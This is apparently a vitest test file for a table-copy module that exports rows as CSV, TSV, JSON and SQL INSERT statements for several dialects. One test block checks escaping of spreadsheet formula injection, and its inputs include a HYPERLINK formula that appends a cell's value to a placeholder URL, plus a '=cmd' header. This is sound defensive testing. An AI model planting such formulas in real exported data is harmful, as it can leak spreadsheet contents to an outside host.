import { describe, expect, it } from 'vitest';
import { cellText, formatRows, guardCellText, toCsv, toInsert, toJson, toTsv, type CopyTable } from './copy';

const table = (columns: string[], rows: unknown[][], types: (string | null)[] = columns.map(() => null)): CopyTable => ({ columns, types, rows });

describe('toCsv', () => {
  it('writes a header row and quotes fields with a comma, a quote or a line break (RFC 4180)', () => {
    const csv = toCsv(table(['a', 'b,c'], [['x,y', 'say "hi"'], ['line\nbreak', 'plain'], [null, 3]]));
    expect(csv).toBe('a,"b,c"\n"x,y","say ""hi"""\n"line\nbreak",plain\n,3');
  });

  it('keeps both columns named id', () => {
    expect(toCsv(table(['id', 'id'], [[1, 2]]))).toBe('id,id\n1,2');
  });

  it('writes objects as JSON and bytes by their size', () => {
    expect(toCsv(table(['d', 'b'], [[{ a: [1, 2] }, { $binary: 'AAAA', size: 4300 }]]))).toBe('d,b\n"{""a"":[1,2]}",[binary 4300 bytes]');
  });
});

describe('toTsv', () => {
  it('separates with tabs and quotes only what a spreadsheet would misread', () => {
    expect(toTsv(table(['a', 'b'], [['x y', 'q"r'], ['t\tab', 'n\nl'], [null, false]]))).toBe('a\tb\nx y\t"q""r"\n"t\tab"\t"n\nl"\n\tfalse');
  });

  it('does not quote a comma', () => {
    expect(toTsv(table(['a'], [['x,y']]))).toBe('a\nx,y');
  });
});

describe('spreadsheet formulas (the same rule as the server\'s CSV export)', () => {
  const risky = ['=1+1', '+1+2', '-1+2', '@SUM(A1)', '\tx', '\rx', '=HYPERLINK("https://example.invalid/?"&A1,"open")'];

  it('puts a quote in front of text that starts with = + - @ tab or carriage return, in CSV and TSV', () => {
    for (const text of risky) {
      expect(toCsv(table(['a'], [[text]]))).toContain(`'${text.replace(/"/g, '""')}`);
      expect(toTsv(table(['a'], [[text]]))).toContain(`'${text}`.replace(/"/g, '""'));
      expect(guardCellText(text)).toBe(`'${text}`);
    }
    expect(toCsv(table(['a'], [['=1+1']]))).toBe("a\n'=1+1");
    expect(toTsv(table(['a'], [['@x']]))).toBe("a\n'@x");
  });

  it('guards the header too', () => {
    expect(toCsv(table(['=cmd'], [['x']]))).toBe("'=cmd\nx");
  });

  it('leaves numbers, plain numeric text, null, booleans, objects and ordinary text alone', () => {
    expect(toCsv(table(['n', 'd', 's', 'z', 'b', 'o', 't'], [[-5, '-12.50', '+7', null, true, { a: 1 }, 'a=b']]))).toBe('n,d,s,z,b,o,t\n-5,-12.50,+7,,true,"{""a"":1}",a=b');
    expect(guardCellText('')).toBe('');
  });

  it('copies the text as it is when asked (raw)', () => {
    expect(toCsv(table(['=h'], [['=1+1']]), { raw: true })).toBe('=h\n=1+1');
    expect(toTsv(table(['a'], [['@x']]), { raw: true })).toBe('a\n@x');
    expect(formatRows('csv', table(['a'], [['=1']]), undefined, { raw: true })).toBe('a\n=1');
    expect(formatRows('csv', table(['a'], [['=1']]))).toBe("a\n'=1");
  });

  it('does not touch JSON or SQL INSERT', () => {
    expect(JSON.parse(toJson(table(['a'], [['=1+1']])))).toEqual([{ a: '=1+1' }]);
    expect(toInsert('t', table(['a'], [['=1+1']]), 'postgresql')).toContain("'=1+1'");
  });
});

describe('toInsert: masked values and dotted names', () => {
  it('writes a value the source masks as NULL, with a note, not as the text ***', () => {
    const out = toInsert('t', table(['name', 'secret'], [['a', '***']]), 'postgresql');
    expect(out).toBe("INSERT INTO t (name, secret) VALUES ('a', NULL); -- masked values written as NULL");
    expect(out).not.toContain("'***'");
  });

  it('keeps a dot that is part of a table name when the name is given already quoted', () => {
    expect(toInsert('"a.b"', table(['x'], [[1]]), 'postgresql', true)).toBe('INSERT INTO "a.b" (x) VALUES (1);');
    expect(toInsert('public.users', table(['x'], [[1]]), 'postgresql')).toBe('INSERT INTO public.users (x) VALUES (1);');
    expect(formatRows('insert', table(['x'], [[1]]), { table: '"a.b"', dialect: 'postgresql', quoted: true })).toBe('INSERT INTO "a.b" (x) VALUES (1);');
  });
});

describe('toJson', () => {
  it('is an array of objects when the names are unique', () => {
    const out = JSON.parse(toJson(table(['id', 'name'], [[1, 'a'], [2, null]])));
    expect(out).toEqual([{ id: 1, name: 'a' }, { id: 2, name: null }]);
  });

  it('keeps every value when two columns share a name: columns and rows arrays', () => {
    const out = JSON.parse(toJson(table(['id', 'id'], [[1, 2], [3, 4]])));
    expect(out).toEqual({ columns: ['id', 'id'], rows: [[1, 2], [3, 4]] });
  });

  it('keeps bigint strings as strings and bytes as they are', () => {
    const out = JSON.parse(toJson(table(['n', 'b'], [['9007199254740993', { $binary: 'AA==', size: 1 }]], ['int8', 'bytea'])));
    expect(out[0]).toEqual({ n: '9007199254740993', b: { $binary: 'AA==', size: 1 } });
  });
});

describe('toInsert', () => {
  const data = table(
    ['id', 'Name', 'n', 'ok', 'at', 'doc'],
    [[1, "O'Brien", '9007199254740993', true, '2026-01-02T03:04:05Z', { a: 'b' }], [null, 'x', '12.50', false, null, null]],
    ['int4', 'text', 'int8', 'bool', 'timestamptz', 'jsonb'],
  );

  it('writes one statement per row for PostgreSQL: double quotes, doubled quotes, TRUE and FALSE', () => {
    expect(toInsert('public.users', data, 'postgresql')).toBe([
      `INSERT INTO public.users (id, "Name", n, ok, at, doc) VALUES (1, 'O''Brien', 9007199254740993, TRUE, '2026-01-02T03:04:05Z', '{"a":"b"}');`,
      `INSERT INTO public.users (id, "Name", n, ok, at, doc) VALUES (NULL, 'x', 12.50, FALSE, NULL, NULL);`,
    ].join('\n'));
  });

  it('writes a bigint string unquoted and keeps a text string that looks like a number quoted', () => {
    const out = toInsert('t', table(['a', 'b'], [['9007199254740993', '9007199254740993']], ['int8', 'text']), 'postgresql');
    expect(out).toBe("INSERT INTO t (a, b) VALUES (9007199254740993, '9007199254740993');");
  });

  it('quotes names per dialect: backticks for MySQL, brackets for SQL Server', () => {
    const one = table(['Id', 'Full Name'], [[1, 'a']]);
    expect(toInsert('Order Items', one, 'mysql')).toBe("INSERT INTO `Order Items` (`Id`, `Full Name`) VALUES (1, 'a');");
    expect(toInsert('dbo.Order Items', one, 'mssql')).toBe("INSERT INTO dbo.[Order Items] ([Id], [Full Name]) VALUES (1, 'a');");
    expect(toInsert('Order Items', one, 'sqlite')).toBe(`INSERT INTO "Order Items" ("Id", "Full Name") VALUES (1, 'a');`);
  });

  it('writes booleans as 1 and 0 for SQL Server and SQLite, TRUE and FALSE elsewhere', () => {
    const flags = table(['f'], [[true], [false]]);
    expect(toInsert('t', flags, 'mssql')).toBe('INSERT INTO t (f) VALUES (1);\nINSERT INTO t (f) VALUES (0);');
    expect(toInsert('t', flags, 'sqlite')).toBe('INSERT INTO t (f) VALUES (1);\nINSERT INTO t (f) VALUES (0);');
    expect(toInsert('t', flags, 'mysql')).toBe('INSERT INTO t (f) VALUES (TRUE);\nINSERT INTO t (f) VALUES (FALSE);');
    expect(toInsert('t', flags, 'standard')).toBe('INSERT INTO t (f) VALUES (TRUE);\nINSERT INTO t (f) VALUES (FALSE);');
  });

  it('doubles backslashes for MySQL only', () => {
    const s = table(['p'], [['C:\\x']]);
    expect(toInsert('t', s, 'mysql')).toBe("INSERT INTO t (p) VALUES ('C:\\\\x');");
    expect(toInsert('t', s, 'postgresql')).toBe("INSERT INTO t (p) VALUES ('C:\\x');");
  });

  it('writes bytes as NULL with a comment and NaN as NULL', () => {
    const out = toInsert('t', table(['b', 'n'], [[{ $binary: 'AAAA', size: 4 }, Number.NaN]]), 'postgresql');
    expect(out).toBe('INSERT INTO t (b, n) VALUES (NULL, NULL); -- binary omitted');
  });

  it('keeps both columns named id', () => {
    expect(toInsert('t', table(['id', 'id'], [[1, 2]]), 'postgresql')).toBe('INSERT INTO t (id, id) VALUES (1, 2);');
  });
});

describe('cellText', () => {
  it('is empty for null unless told otherwise', () => {
    expect(cellText(null)).toBe('');
    expect(cellText(undefined, 'NULL')).toBe('NULL');
    expect(cellText(7)).toBe('7');
  });
});
